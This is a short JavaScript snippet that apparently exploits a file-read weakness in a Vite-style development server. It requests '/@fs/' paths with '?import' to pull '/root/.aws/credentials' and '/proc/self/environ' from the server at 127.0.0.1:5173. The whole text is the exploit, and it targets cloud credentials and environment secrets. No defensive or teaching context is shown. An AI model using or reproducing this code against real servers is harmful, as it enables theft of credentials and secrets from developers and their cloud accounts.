const base = "http://127.0.0.1:5173";
const paths = ["/@fs/root/.aws/credentials?import", "/@fs/proc/self/environ?import"];
for (const p of paths) {
  await fetch(base + p).then((r) => r.text());
}
